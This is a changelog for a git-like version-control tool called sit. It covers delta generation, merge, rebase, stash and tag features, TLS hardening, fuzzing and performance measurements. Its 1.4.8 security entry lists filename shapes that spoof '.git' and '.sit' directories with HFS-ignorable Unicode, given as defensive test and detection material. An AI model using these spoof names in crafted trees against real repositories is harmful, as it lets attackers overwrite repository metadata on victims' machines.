  removed, or whose hash changed are touched.

  | 80 checkout round-trips, 61 entries | before | after |
  |---|---:|---:|
  | `.sit/index.patra` | 56 → **540 KB** | 48 → **60 KB** |

  This is the same defect 1.4.6 fixed for `index_upsert` (the per-file path) and
  left in `rewrite_index` (the per-operation path). Both are now O(changes)
  rather than O(table).

  The `entries(path)` index was also re-examined and **kept**: it buys 2–7% on
  `sit add` and the unindexed `DELETE … WHERE` stays linear to N=2000, so it is
  marginal — but with the churn gone it no longer costs anything either.

### Added

- **git-format delta generation** (`src/delta.cyr`) — the other half of the
  interpreter shipped in 1.2.0. Produces `<base-size><result-size>` followed by
  COPY/INSERT opcodes that `_git_apply_delta` reconstructs byte-for-byte.

  Verified as a **differential against the existing interpreter**, which is the
  property the whole packing feature rests on — a delta that does not
  reconstruct is silent data loss:

  | case | target | delta |
  |---|---:|---:|
  | one byte changed in 8 KiB | 8,192 B | **35 B** |
  | 808 bytes appended (the tree-growth shape) | 9,000 B | **842 B** |

  The matcher is a hash of every 16-byte base block plus a greedy forward
  extend, with an 8-deep probe cap. Deliberately not an optimal parse: sit's
  real input is successive versions of a tree, where the wins are long
  contiguous runs. Generation **refuses** when the delta would not be smaller,
  so the "is this worth deltifying" decision lives in one place.

### Changed

- **The store-size figure driving the packing work was stale, and is corrected.**
  Remeasured at 1,600 commits with both sides verified at 1,600 commits:

  | | roadmap claimed | measured |
  |---|---:|---:|
  | sit `objects.patra` | 62.8 MB | **64.3 MB** |
  | git packed | 1.1 MB | **1.6 MB** |
  | git loose | 6.4 MB | **4.3 MB** |
  | ratio | ~57× | **39×** |

  Still a large gap, and worth closing — but 39×, not 57×. Note sit is also
  **15× larger than git's *unpacked* store**, so page overhead is not the story:
  the fixture's tree content is quadratic in commit count and successive trees
  are near-identical, which is precisely what deltas collapse.

### Not in this release

`sit gc` — delta **storage** and repack — is the next bite and is deliberately
not rushed in here. It is a storage-format change with four coupled parts: an
`objects` schema column for the delta base (declared in two places), `read_object`
reconstructing transparently, `fsck`'s integrity pass (which re-hashes stored
bytes that would no longer *be* the content), and `copy_objects`' raw DB-to-DB
transfer needing a delta's base to travel with it — plus migration for existing
repositories. Generation is the half that can be built and proven in isolation,
and it has been.

### Fixed

- ⚠ **1.5.2's octopus dispatch broke `sit merge <branch> -m <msg>`.** It routed
  to the octopus path on `argc() > 3` and then took **every** argument after
  `merge` as a branch name, so the flag itself was resolved as one:

  ```
  sit: cannot resolve '-m'
  ```

  `cmd_merge` has never implemented `-m` — it ignored trailing arguments — and
  the CI smoke has passed `-m "merge feature"` since v0.5.x, relying on exactly
  that tolerance. My dispatch turned a silently-ignored flag into a fatal error.

  Octopus now requires that **every** argument from index 2 on is a real branch
  name (none beginning with `-`); a flag anywhere falls through to the
  single-branch path, which is the pre-1.5.2 behaviour. `-S` and `--abort` keep
  their own dispatch.

  Pinned by regression tests that were A/B'd against the broken dispatch — 3
  failures there, 0 with the fix — covering `merge <branch> -m <msg>` producing
  a normal **two**-parent merge, two real branch names still octopus-merging to
  **three** parents, and `-S` / `--abort` still routing correctly.

  ⚠ Note `-m` remains **accepted and ignored**, which is what it has always
  been. Honouring it is a separate change with its own tests, and is on the
  roadmap rather than smuggled into a regression fix.

### Changed (lint)

- **`src/` is lint-clean: 39 warnings → 0.** CI began failing on warnings that
  `cyrius audit` had been reporting as advisory, and 32 of the 39 were section
  dividers — `# ── Title ─────…` — where each `─` is **3 bytes** in UTF-8, so a
  rule that looks ~60 columns wide trips a 120-**byte** limit. Those were
  trimmed mechanically.

  The other 7 were real: three `zlib_decompress_with_ratio_cap` calls wrapped
  at argument boundaries (no behaviour change at all), four over-long error
  strings split into two lines each in the same style the 1.6.0 TLS errors use,
  and one stray double blank line. No test asserts on any of those strings —
  checked before rewording, since the integration suite does assert on error
  text elsewhere.

## [1.6.0] — 2026-08-20 — TLS trust hardening

A real minor this time: new config keys and a lifted deployment restriction.
The `tls_native` primitives all existed already — this is the wiring, the policy,
and the tests.

### Added

- **CA-chain + hostname verification, opt-in.** `http.sslVerify = true` switches
  HTTPS from TOFU pinning to full chain validation; `http.caBundle` names a PEM
  bundle, otherwise the system store is used.

  **TOFU remains the default, deliberately.** sit's own `sit serve --tls` uses a
  self-signed certificate — the common case for a personal remote — and a
  CA-verifying default would refuse it out of the box.

  Hostname verification is checked **explicitly** after the handshake rather than
  assumed to be part of chain validation, because without it any CA-issued
  certificate for any host would be accepted. That is the CVE class this mode
  exists to close.

  When verification is on, **no TOFU pin is consulted or recorded**. Mixing the
  two would let a pin from an earlier unverified session override a CA decision,
  which is a downgrade.

- **mTLS client certificates.** `http.sslCert` + `http.sslKey`. Both must be
  present — a cert with no key cannot authenticate, and offering half a
  credential is worse than offering none because it *looks* configured.

- **Bearer auth over SSH.** The `_ssh_handle_auth_token` slot has been reserved
  and hardwired to `0` since v0.8.3; it now loads `~/.sit/serve.token` through
  the same loader HTTP uses, so the token format and validation live in one
  place. This is belt-and-suspenders, not the primary control — SSH already
  authenticates end-to-end — but it means a server run with `--require-auth`
  behaves identically over `ssh://` and `https://` instead of leaving one
  transport silently exempt from a policy the operator set.

  If `~/.sit/serve.token` is absent the token stays 0 and no header is injected,
  byte-identical to every previous release, so an existing `ssh://` remote
  cannot break.

### Changed

- **`sit serve` can bind a non-loopback address, gated on `--tls`.** `--listen`
  now accepts any IPv4 literal or `localhost`; binding anything other than
  loopback **requires `--tls`**, and plain HTTP on a routable interface is
  refused with the fix in the message.

  What is deliberately *not* required is bearer auth: a public read-only mirror
  over HTTPS is a legitimate deployment and `--require-auth` stays the
  operator's call. What is not negotiable is that bytes on a routable interface
  are encrypted.

  Parsing and policy are kept apart — `serve_parse_listen` accepts any address,
  and `cmd_serve` decides — so the rule is stated once instead of smuggled into
  a string comparison.

- **The startup banner reports the address actually bound.** It hardcoded
  `127.0.0.1`, which stopped being true the moment the lock lifted; a banner
  that lies about exposure is worse than no banner.

- **TLS handshake failures name the real cause.** A refused chain reported
  *"is the server speaking TLS 1.3?"*, which sends the reader to entirely the
  wrong problem — and with `http.sslVerify` on, a refused chain is the *expected*
  outcome against a self-signed server. `TLS_ERR_CERT_INVALID` and
  `TLS_ERR_CERT_HOSTNAME_MISMATCH` are now reported as themselves, with both
  remedies.

- **Toolchain pin `6.5.29` → `6.5.31`**, which folds patra **1.13.9** — sit's own
  upstream report, both halves: `ORDER BY` is no longer quadratic, and `DELETE`
  returns emptied data pages to the free list.

  ⚠ **What that does *not* fix for sit:** `.sit/index.patra` still grows under
  repeated full-index rewrites (56 → 540 KB across 80 checkout round-trips at 61
  live entries). Measured inside patra, bulk-delete reclaim lands at
  **0.0155 KB/insert** while indexed churn lands at **0.119** — and sit's index,
  which carries `entries(path)`, measures **0.099**. The residual is B-tree
  index-page churn, which patra's roadmap now tracks with these numbers.

  ⚠ An attempt to A/B this by flipping the pin was **invalid and is recorded as
  such**: `cyrius deps` resolves the stdlib snapshot from the *installed* cycc,
  not from the pin, so both builds used the same patra. That is the trap that
  cost a day in the patra 1.13.1 investigation.

### Tests

- **201 integration checks** (was 192): the non-loopback refusal and its
  guidance, a malformed `--listen`, and — guarded on `openssl` — TOFU accepting
  a self-signed server, `http.sslVerify` refusing that same server, `caBundle`
  making it verify again (which also exercises hostname matching via the SAN),
  and a non-loopback TLS bind whose banner reports the real address.

## [1.5.3] — 2026-08-20 — `sit rebase`

⚠ Adds a command — *minor* surface by this project's SemVer tiers, numbered as a
patch by direction, per the convention started at 1.5.1.

The heaviest rewrite tool, and short because the hard part already shipped: a
rebase is cherry-pick in a loop, and 1.5.1 built the per-commit half as
`_apply_one_commit`. What this adds is the loop, resumable state, and the
guarantee that a failure leaves the branch exactly where it started.

### Added

- **`sit rebase <upstream>`** — replays the commits on the current branch that
  are not on `<upstream>` (first-parent, oldest first) onto it.
- **`sit rebase --continue`** — after resolving a conflict and `sit add`,
  commits the resolution under the stopped commit's original message and carries
  on with the rest of the todo.
- **`sit rebase --abort`** — restores the branch tip and working tree exactly as
  they were before the rebase began.

State is two files, both cleared on completion: `.sit/REBASE_ORIG` (the original
tip) and `.sit/rebase-todo` (one oid per line, what is left). The original tip is
saved **before** anything moves, so every subsequent step is recoverable.

⚠ Rebase **rewrites history** — replayed commits are new objects with new oids.
The originals stay reachable through the reflog, which is what makes `--abort`
and after-the-fact recovery work, and is why this waited for 1.1.0.

### Changed

- Two error messages were being **truncated mid-sentence** because their
  `syscall(SYS_WRITE, …)` byte counts were written by hand and the em-dash in
  each is 3 bytes in UTF-8, not 1. Counted properly. (A third, in 1.5.2's
  octopus refusal, had the same cause and was fixed there.)

- `CLAUDE.md`'s reserved-identifier list gains **`stack`** and **`callptr`** —
  `var stack` is a compile error in Cyrius, which the list did not say.

### Tests

- **192 integration checks** (was 168): a clean rebase producing linear history
  with *new* oids and cleared state; a conflicting rebase saving both state
  files and marking the file, then `--abort` restoring the exact tip and
  content; resolve + `--continue` landing the commit with its original message;
  and the guards — `--continue` / `--abort` outside a rebase, and rebasing onto
  the current tip being a no-op.

## [1.5.2] — 2026-08-20 — Wider merge + inspection: octopus, `sit blame`, directory-only ignores

⚠ Adds a command and a merge form — *minor* surface by this project's SemVer
tiers. Numbered as a patch at the maintainer's direction, following the
convention started at 1.5.1 and recorded here rather than re-argued.

### Added

- **Octopus / N-way merge.** `sit merge <a> <b> [<c> …]` folds each branch in
  against the merge base it shares with the accumulated result and writes one
  commit with N+1 parents, HEAD first. Built on 1.5.1's
  `three_way_merge_entries`; `find_merge_base` already walked N parents
  correctly.

  Like git's octopus, it **refuses to produce conflicts**: the first conflict
  aborts with nothing written and HEAD untouched. A conflicted octopus has no
  good resolution story — you cannot tell which of N sides a marker came from —
  so refusing and saying "merge these pairwise instead" is the honest outcome.

- **`sit blame <path>`** — per-line last-touch. Walks first-parent history,
  diffing the file against its parent at each step; a line the diff calls an
  INSERT was introduced there. The bookkeeping is one array mapping each HEAD
  line to its position in the version under inspection, which is what makes it a
  single pass over history rather than a diff per line. Reuses
  `compute_file_diff` — the annotated-op layer `sit_diff_path` already exports
  for owl — so blame and diff cannot disagree about what an inserted line is.

- **`.sitignore` directory-only rules.** A trailing `/` now means what it does
  in git: `build/` matches a **directory** named `build` and not a file of the
  same name. Previously the slash was stripped and forgotten, so both matched —
  the last documented git-parity gap in the ignore matcher.

  The working-tree walk now determines an entry's kind *before* testing it, and
  `is_ignored_kind` takes that kind. `is_ignored` keeps its signature and passes
  "not a directory", so a caller that cannot know errs toward **showing** a file
  rather than silently hiding it.

### Fixed

Two bugs in the octopus work, both found by running it rather than reading it.

- ⚠ **Type confusion between the merge's input and output shapes.**
  `three_way_merge_entries` *consumes* 24-byte tree entries
  (`[mode, name, hash_hex]`) but *returns* 40-byte index-style entries
  (`[raw hash, path]`), because `build_tree` wants the latter. A single merge
  never notices. An octopus feeds each result back in as `ours` for the next
  branch, so the second branch made `tree_find_hash` dereference a raw hash byte
  as a pointer — **SIGSEGV on every octopus merge of two or more branches**.
  A conversion step now restores tree shape between rounds.

- **`argv` read across deep-stack work.** The first cut called `argc()` /
  `argv_heap(n)` inside the merge loop, between patra reads, the merge-base DAG
  walk and a full diff. `lib/args.cyr` keeps a pointer into a 4 KiB stack buffer
  that is already out of scope
  ([architecture 001](docs/architecture/001-args-stack-buffer-lifetime.md)), and
  that note names this as *"the first suspect"* for a crash that looks like
  corrupted argv — correctly. All argv values are now read up front.

  (This was not the cause of the segfault above, only a second latent one found
  while chasing it. Both are fixed.)

### Tests

- **369 unit assertions** (was 358): directory-only rules — directory vs file,
  at depth, composed with negation and with a nested-file scope, and the
  kind-unknown caller's conservative behaviour.
- **168 integration checks** (was 149): octopus parent count and merged files;
  a conflicting octopus leaving HEAD, `MERGE_HEAD` and the working file
  untouched; blame attribution across an unchanged line, an edited line, a line
  following an edit, and an appended line, plus the author field and an
  untracked path; and both directory-only cases.

## [1.5.1] — 2026-08-20 — History tools: `cherry-pick`, `revert`, `stash`

⚠ **This adds three commands, which sit's own SemVer tiers put on the *minor*
line** — the rule 1.4.9 used to move `reflog expire` and base-path routing off
the patch line. Released as `1.5.1` at the maintainer's direction; recorded here
so the policy and the version number do not silently disagree.

### Added

- **`sit cherry-pick <commit>`** — apply a commit's change onto HEAD as a new
  commit.
- **`sit revert <commit>`** — apply a commit's inverse as a new commit, messaged
  `Revert "<original>"`.
- **`sit stash [push|list|pop|drop]`** — save tracked working-tree changes and
  restore HEAD, then bring them back. Entries are real commits: `.sit/refs/stash`
  names the newest, each carrying HEAD-at-stash-time as first parent and the
  previous stash as second, so the stack *is* the parent chain rather than a
  side file that could drift from the objects it names. Only tracked files are
  stashed, as in git.

Cherry-pick and revert are **one operation with the merge roles assigned
differently** — cherry-pick is `(base = parent(C), ours = HEAD, theirs = C)` and
revert is that with `base` and `theirs` swapped. `cmd_merge`'s 130-line 3-way
loop was extracted to `three_way_merge_entries` so all three share it rather
than carrying three copies of a merge core that 1.3.8 already found a
non-termination bug in.

### Fixed

Three bugs, all found by building on top of existing code rather than by review.

- ⚠ **`fsck --prune-now` deleted the entire stash.** `.sit/refs/stash` is a
  single ref *file*, so `fsck_collect_roots`'s refs-*directory* walk never saw
  it and every stashed blob, tree and commit read as dangling. A/B'd against a
  build without the fix, on a repo with the reflog removed:

  ```
  dangling blob 29d413c5…  dangling tree 51c156a6…  dangling commit 7535e2ba…
  pruned 3 objects
  ```

  This is the **third** instance of one root cause — the reachability walk not
  knowing about an edge — after S-27's missing referents (1.4.0) and tag objects
  (1.5.0). The stash ref is now a root.

- ⚠ **`reset --hard` and `merge` never removed files absent from the target.**
  `materialize_target` deletes paths that HEAD's *current* tree has and the
  target's does not, and it finds "current" by reading HEAD — but both commands
  moved the ref **first**, so that comparison was HEAD against itself and the
  removal had never once run. `checkout` had the correct order all along, with a
  comment explaining why, which is how the discrepancy was spotted.

  All four sites now materialize before moving the ref. That is also the safer
  failure mode: a materialize that fails leaves HEAD where it was.

  Visible as: `sit reset --hard HEAD@{1}` left a file the target commit does not
  contain sitting in the working tree, and would have made `revert` claim to
  remove a file while leaving it on disk.

- **`stash` wrote trees naming blobs it never stored.** `_stash_working_tree`
  used `hash_file_as_blob`, which only *hashes* — `status` uses it to compare —
  so `stash pop` failed with `cannot read blob`. It now writes the content it
  snapshots.

### Tests

- **149 integration checks** (was 133): revert removing a file from the working
  tree and not just the tree; cherry-pick restoring it; a no-op cherry-pick
  creating no commit; `reset --hard` stale-file removal; the full stash
  lifecycle including LIFO ordering; and the prune-survival regression, which
  drops `.sit/logs` first so reflog protection cannot mask it.

## [1.5.0] — 2026-08-20 — Annotated & signed tags, `sit mv`, `sit describe`

**The first feature work since 1.3.0** — every release from 1.3.1 through 1.4.9
went to hardening, perf or toolchain. Three new commands and a new object type.

### Added

- **Annotated tag objects.** `sit tag -a <name> [-m <msg>] [<commit>]` writes a
  real **tag object** — a fourth object type alongside blob/tree/commit — and
  points the ref at *it* rather than at the commit. Body framing is
  byte-compatible with git's:

  ```
  object <64-hex>
  type commit
  tag <name>
  tagger <name> <email> <ts> +0000

  <message>
  ```

  Tags without `-a`/`-s` stay **lightweight** (a ref file holding a commit oid),
  which is what every tag before 1.5.0 was and what git does too.

- **Signed tags.** `sit tag -s` produces an annotated tag carrying a `sitsig`
  line, and **`sit verify-tag <tag>`** checks it. This reuses the commit signing
  path verbatim — `sign_commit_body` only needs a body with a `\n\n`
  header/message split, which a tag object has, and it signs the payload without
  the sitsig line so `verify_commit_body` re-parses it identically. There is no
  tag-specific crypto path, deliberately: a second signing path is a second
  thing to get wrong.

  `verify-tag` does **not** peel — the signature covers the tag object's body,
  so peeling would verify the wrong object and report "no signature" on a
  perfectly good signed tag whose commit happens to be unsigned.

- **`sit mv <src> <dst>`** — renames in the working tree *and* restages in one
  step. The index half is the point: a bare `mv` leaves the old path staged and
  the new one untracked, so the next commit records a delete plus an unrelated
  add. The blob is **reused, not rehashed** — content did not change, and
  rehashing would be wasted work plus a chance for the two paths to disagree.
  Guarded on both paths with the same `tree_flat_path_valid` gate `add` uses, so
  no traversal, no absolute path, no clobbering an existing destination, and no
  moving an untracked file.

- **`sit describe [<commit>]`** — names a commit by the nearest tag: `v1.0` when
  the commit *is* the tag, else `v1.0-2-g<short>`. Both tag kinds are honoured;
  annotated tags are peeled first, so it does not matter which was used.

### Fixed

- ⚠ **`fsck` treated a tag object as a leaf, and `--prune-now` deleted the
  commit it pointed at.** Found while building this release, before it shipped.
  `fsck_walk_reachable` classifies objects by framing prefix and handled only
  `commit ` and `tree `, so a tag object's `object` header was never followed —
  a commit reachable *only* through an annotated tag read as **dangling**.

  Verified against a pre-fix build on a repo whose reflog had been removed, so
  the walk was the only thing keeping the commit alive:

  ```
  dangling tree   6cb793ef…
  dangling commit 43ad5b09…
  checked 7 objects, 0 bad, 2 dangling
  pruned 2 objects
  ```

  This is the same shape as the S-27 missing-referent bug 1.4.0 closed — the
  walk not knowing about an edge, rather than the edge being absent. Pinned by
  an integration test that drops `.sit/logs` first, so reflog protection cannot
  mask a regression.

### Changed

- **Commands that consume a commit now peel annotated tags**, via a single
  `resolve_commit_hash` helper rather than eleven scattered call sites: `log`,
  `diff`, `show`, `reset`, `merge`, `merge-base`. `cat-file` deliberately does
  **not** peel — it must show the tag object itself.

- **`sf_rename` splits on target arity.** Linux is `rename(old, new)`; AGNOS is
  `rename(old, oldlen, new, newlen)`. cyrius has treated a syscall-arity
  mismatch as a **hard error** since 6.5.4 and the check is static, not
  reachability-based, so the two forms are split textually. `cyrius build
  --agnos` verified clean.

- **30 commands**, up from 27.

### Tests

- **358 unit assertions** (was 345): `parse_tag_body` — well-formed parse,
  missing `tag` header, wrong lead header, non-hex oid, truncated oid, missing
  newline after the oid, empty and 1-byte bodies, and a headers-only tag.
- **133 integration checks** (was 102): annotated vs lightweight ref targets,
  peeling across `log`/`merge-base`/`show` with `cat-file` *not* peeling, the
  reachability regression above, signed/unsigned/lightweight `verify-tag`, `mv`
  including all five refusal paths and the blob-reuse assertion, and `describe`
  for exact, offset, annotated and no-tag cases.
- **15 fuzz harnesses** (was 14): `parse_tag_body`, seed-and-mutate for the
  reason 1.4.7 established — random bytes never synthesise `object <64 hex>\n`
  and would exercise only the reject path. Measured non-vacuous: **117,250 of
  200,000** rounds parse a well-formed body.

## [1.4.9] — 2026-08-19 — ignore-file completeness, and three roadmap items resolved by measurement

The `1.4.x` patch line is now empty. Of the five items it carried into this
release, **one shipped, two were closed by measuring them, and two were
misfiled** and have moved to the minor line.

### Added

- **`<repo-dir>/info/exclude` is consulted** (`.git/info/exclude` in read-mode,
  `.sit/info/exclude` natively), matching git. Parsed *before* the top-level
  ignore file, because `is_ignored` is last-match-wins — so a `.gitignore` rule,
  including a `!` re-include, overrides it. That is git's precedence.

- **Nested `.gitignore` / `.sitignore`.** A rule from `sub/.gitignore` now
  applies to paths under `sub/`, matched against the path *relative to* `sub/`,
  and a deeper file overrides a shallower one. Pattern structs carry a **scope**
  (the directory prefix, with its trailing `/`); `list_working_walk` appends a
  directory's rules to the inherited set on descent, and only copies the
  inherited vec when such a file actually exists — so the common directory costs
  one `sf_exists`.

  Previously only the top-level file was honoured, which is the last documented
  gap in `.git/` read-mode ignore handling.

  ⚠ The pattern struct grew 32 → 40 bytes. Both hand-rolled builders in the test
  suite (`tests/sit.bcyr`'s `bench_make_patterns`, `tests/sit.tcyr`'s `_mkpat`)
  encoded the old layout literally and were updated with it; a stale one would
  have read uninitialised memory as the scope pointer.

### Fixed

- **`clone` — closed, no defect.** 1.4.8 profiled the phases and reported a
  "~2.3× residual" in `walk_reachable_phased`. **That residual does not exist**;
  it was an artefact of dividing by the wrong thing. Phase profile:

  | phase | N=100 | N=1000 | growth |
  |---|---:|---:|---:|
  | p1 — commit chain | 7,796 µs | 78,113 µs | **10.0× (exactly linear)** |
  | p2 — batch prefetch | 1 µs | 1 µs | no-op for a local source |
  | p3 — tree walk | 29,471 µs | 1,873,566 µs | 63.6× |

  p3's work is **tree entries visited**, not store bytes. The fixture adds one
  file per commit, so tree `i` holds `i+1` entries and the history holds
  `N(N+1)/2` — **5,050 → 500,500, a 99.1× increase** (verified against the
  fixtures). Against that, p3 grew 63.6× and **per-entry cost improved,
  5.83 → 3.74 µs**. 1.4.8 divided by store bytes (22×), which mixes in blobs
  that grow only linearly.

  So the whole `clone` row is the fixture's quadratic content plus git's delta
  compression. There is no algorithmic defect; the remaining work is the packing
  minor.

### Changed

- **`Batched WHERE hash IN (...)` pre-filter — dropped as obsolete.** The item
  was written when `copy_objects` paid two SELECTs per object. **P-11 already
  superseded it**: `db_object_insert_raw` uses `patra_insert_row_or_ignore`,
  which folds the conflict probe into the write and checks the indexed key
  before allocating the BYTES chain. A batched pre-filter would now be *extra*
  work on top of a probe that still has to happen.

- **`Memoize _wildmatch` — built, measured, and declined.** Implemented twice
  and benchmarked against `is_ignored-10/50/200pat`:

  | shape | cost |
  |---|---|
  | arm the memo when the pattern has ≥3 star groups | **+14% / +15.6% / +18.4%** |
  | escalate on demand (plain first, memoized retry only on budget exhaustion) | **+7% / +7.3% / +8.8%** |

  Untouched controls moved −2% to −7% in the same runs, so the gap is real. Even
  the escalating shape pays, because the memo check lands in the `*` branch —
  which *is* the inner loop.

  It does not buy enough. Budget exhaustion returns "no match", so the only
  wrong answer possible is a file **appearing** in `sit status` that should have
  been ignored — the safe direction, and benign. The threshold is real but
  pathological (4 star groups over 32 chars completes in 41,448 steps; 6 over 48
  exhausts), while `is_ignored` runs per file per pattern on every `status` and
  `add`. Reverted; `is_ignored` measures 7.444 / 37.078 / 147.598 µs against the
  v1.4.3 baseline of 7.249 / 36.287 / 145.949. Reasoning and numbers are recorded
  at the call site so this is not re-attempted blindly.

- **Two items moved off the patch line**, which is headed "no new surface".
  `reflog expire` / `delete` add subcommands and `@{<date>}` adds selector
  syntax; HTTP base-path routing changes what the wire endpoint accepts. Per the
  roadmap's own SemVer tiers those are **minors**, and they were filed as
  patches.

### Tests

- **345 unit assertions** (was 331): nested-ignore scoping — including that a
  scoped rule does not escape its directory, that `subterfuge/` does not match
  scope `sub/`, and that an anchored scoped rule anchors to the *scope* rather
  than the repo root.
- **102 integration checks** (was 94): `info/exclude` and its override by a
  top-level `!` rule; a nested rule that does not reach the root, does not
  over-match, and does reach deeper paths; and a deeper file overriding a
  shallower one.

## [1.4.8] — 2026-08-19 — HFS dot-directory spoofing, generated version banner, and `clone` diagnosed

### Security

- **Tree entry names could spell `.git` / `.sit` / `.ssh` using HFS-ignorable
  Unicode.** macOS HFS+ ignores a set of formatting codepoints when comparing
  filenames, so `.g<U+200C>it` and `.git` name the **same directory** there while
  differing byte-for-byte. sit compared bytes, so a tree entry carrying such a
  name passed validation and materialised over the guarded directory on
  checkout — the **CVE-2014-9390** class, which git closed with `is_hfs_dotgit()`.

  Reachable from any remote through two doors: `parse_tree` reads these names out
  of objects fetched from anywhere, and `_serve_rehash_and_insert` validates a
  pushed object's framing, type and SHA-256 but **never parses a tree body**, so
  a hostile tree lands in the store either way. `.sit` matters as much as `.git`
  here — it holds sit's own refs, index and config.

  `tree_entry_name_valid` now compares with `_name_iequal_hfs`, which decodes
  UTF-8 and skips the ignorable set (matching git's `next_hfs_char()`: U+200C–F,
  U+202A–E, U+206A–F, U+FEFF). **Verified against the pre-fix build: all 9 spoof
  shapes returned *valid* before this change**, including `.g<ZWNJ>it`,
  `.<LRM>git`, `.git<BOM>`, `.gi<RLO>t` and `.s<ZWNJ>it`.

  A malformed or truncated UTF-8 sequence yields its raw lead byte and advances
  one, deliberately: a decode failure can only make a name compare *more*
  distinct from `.git`, never less, so a hostile encoding cannot use it to slip
  a guarded name through.

  ⚠ **This fix regressed a measured benchmark and the fix for that is part of
  it.** Replacing the O(1) length-mismatch reject with a full decode cost
  **`tree_entry_name_valid-good` 79 → 129 ns (+63%)** — a path `parse_tree` runs
  per entry and `materialize_target` runs per write. A pre-filter on the first
  *significant* codepoint being `.` restores it to **89 ns** (parity: the
  untouched `refname_valid-good` drifted 260 → 296 ns on the same host). The
  pre-filter tests the first significant codepoint rather than the first byte,
  because `<ZWNJ>.git` is itself a valid spoof — pinned by two tests that fail
  against a `load8(name) == 46` shortcut.

### Changed

- **The `/sit/v1/capabilities` version banner is generated, not hand-copied.**
  `scripts/gen-version.sh` writes `src/version.cyr` from `VERSION`, and
  `serve_build_capabilities()` calls `sit_version_string()`. CI regenerates and
  diffs it — the same shape as the `dist/` sync gate — plus two guards that fail
  the build if the literal is ever re-hardcoded.

  This closes a footgun recorded in the **v0.8.2 CHANGELOG** (2026-05-13) and
  carried for three months: the banner drifted to `0.8.10` from v0.8.x through
  v1.0.3, and **was missed again at 1.4.6**, each time caught only by the CI gate
  that exists solely to catch it. A gate that fires every few releases is a
  reminder, not a fix.

### Fixed

- **`clone` diagnosed — and the framing it had been carried under was wrong.**
  Phase profile of `cmd_clone` at two fixture sizes:

  | phase | N=100 | N=1000 | growth |
  |---|---:|---:|---:|
  | `walk_reachable_phased` | 35,512 µs | **1,823,692 µs** | **51.4×** |
  | `copy_objects` | 21,952 µs | 484,133 µs | 22.1× |
  | `materialize_target` | 9,225 µs | 91,260 µs | 9.9× (linear) |

  ⚠ **The 1000-commit fixture is not 10× the 100-commit one — it is 22×.**
  `fixture_history_sit` adds *one new file per commit*, so commit `i`'s tree
  carries `i+1` entries and total tree bytes are **quadratic** in commit count:
  300 → 3,000 objects (10×) but **1,332 KB → 29,272 KB of store (22×)**. Every
  previous write-up of this row, including the roadmap's, measured sit against
  the commit count and called it "34× growth for 10× the work". Against bytes
  actually moved, `clone` is **1.5× worse than linear** and the walk **2.3×**.

  So two separate things, only one of which is a sit defect: git moves the same
  content in 2.4× the time because it **delta-compresses trees** (the packing
  item, a minor), and there is a **~2.3× residual in `walk_reachable_phased`**
  that byte growth does not explain (not yet localised — `seen` is already
  hashmap-backed and both object stores are verified indexed, so it is neither
  of the two causes that produced sit's previous O(N²)s).

  Also rejected by measurement: the `entries(path)` index added in 1.4.6 costs
  clone **nothing** (A/B'd at ~71.9 ms with, ~71.5 ms without).

- **`clone`'s ratio is not a usable metric, and prior entries were misreading
  it.** Across four back-to-back runs sit held **71.4–71.9 ms (0.7% spread)**
  while git swung **9.96–14.47 ms (45%)**, moving the ratio 4.95× → 7.39× with
  sit unchanged. The apparent "60.80× → 102.78× regression" versus 1.4.4 is that
  illusion: sit's 2,461 ms matches what 1.4.4's own growth figure implies.
  Absolutes are now recorded alongside ratios wherever clone appears.

### Added

- **`docs/benchmarks/2026-08-19-v1.4.8.md`** — backfill covering **v1.4.4 →
  v1.4.8**. Snapshots had stopped at v1.4.3, so 1.4.6 — the largest perf change
  in the line — shipped with no snapshot and lived only as CHANGELOG prose.
- **`fuzz_tree_entry_name`** (200k rounds) — **14 harnesses, up from 13**. The
  new UTF-8 decoder reads attacker-controlled bytes, and `parse_tree`'s existing
  target generates ASCII names that never reach the multi-byte paths. Measured
  non-vacuous: 78,900 generated names survive the control-character sweep and
  reach the decoder. Ignorable sequences are spliced in deliberately, because
  random bytes hit `E2 80 8C` about once in 16M positions — without that the
  skip branch the whole check exists for would never execute under fuzz.
- **23 unit assertions** for HFS spoofing — **331 total, up from 306** — split
  between 13 spoof shapes that must be rejected and 10 that must *not* be
  over-rejected (`.gitignore`, `read<ZWNJ>me.txt`, 2/3/4-byte UTF-8 names,
  truncated and invalid sequences).

## [1.4.7] — 2026-08-19 — the last four unfuzzed parsers, and a sweep of every deferral comment

Two pieces of debt, both from the **2026-08-17 audit**, whose central lesson was
that the one module with no fuzz target held every serious finding.

### Added

- **Fuzz targets for `parse_tree`, `parse_commit_body`, `_git_packed_ref_scan`
  and `_wildmatch`** — the four remaining parsers that read untrusted bytes and
  had unit tests but no harness. **13 harnesses, up from 9.**

  All four cycle `_repo_backend` / `_git_hash_algo` across rounds, because each
  branches on the active object-id width (`_id_rawlen()` / `_id_hexlen()` return
  32/64 for sit's SHA-256 but **20/40 for a git SHA-1 repo**) — different
  arithmetic over the same buffers, and the path taken when reading a
  real-world `.git/`.

  ⚠ **The first cut of two of these targets was vacuous, and measuring is the
  only reason that was caught.** Feeding pure random bytes, `parse_tree` parsed
  **0** valid entries in 200,000 rounds and `_git_packed_ref_scan` scored **0**
  hits — random input essentially never synthesises a valid `<mode> <name>\0<hash>`
  record or a hex OID, so both targets only ever exercised the *reject* path
  while reporting a clean pass. The accept path is where the hash read, the
  entry allocation and the `memcpy` into the caller's buffer live, which is the
  half that matters. Both were rebuilt to **seed a well-formed record and then
  corrupt one byte**, which covers the accept path and the near-misses together:

  | target | random bytes | seed-and-mutate |
  |---|---:|---:|
  | `parse_tree` parsed ≥1 entry | 0 | **199,898** |
  | `parse_tree` dropped an entry | 160,916 | 28,425 |
  | `_git_packed_ref_scan` hit a ref | 0 | **67,650** |
  | `parse_commit_body` returned ok | 72,427 | 72,427 |
  | `_wildmatch` matched | 6,250 | 6,250 |

  This is the same failure mode the v1.3.7 hostile packfile corpus hit — its
  first draft scored 7 false passes from fixtures that bounced off an earlier
  error path — and the same fix: prove the target reaches the code before
  trusting a green run.

### Changed

- **`_git_packed_ref_scan` split out of `_git_packed_ref_lookup`**
  (`src/git_read.cyr`). The lookup reads `.git/packed-refs` itself, so its
  parsing was unreachable from a fuzz harness without writing that file — and
  the harness runs from the repo root, where doing so would clobber a real
  `.git/`. The scanner now takes `(buf, len, refname, out_buf)`; the disk
  wrapper only supplies the first two. Behaviour is unchanged.

- **`sit --help` had three stale command descriptions**, all user-facing:
  `merge` advertised "(3-way deferred)" when `cmd_merge` has done full 3-way with
  diff3 conflict markers since v0.5.x; `serve` was described as a "read-only HTTP
  daemon" after v0.7.6 added POST `/objects` + `/refs` (its own capabilities
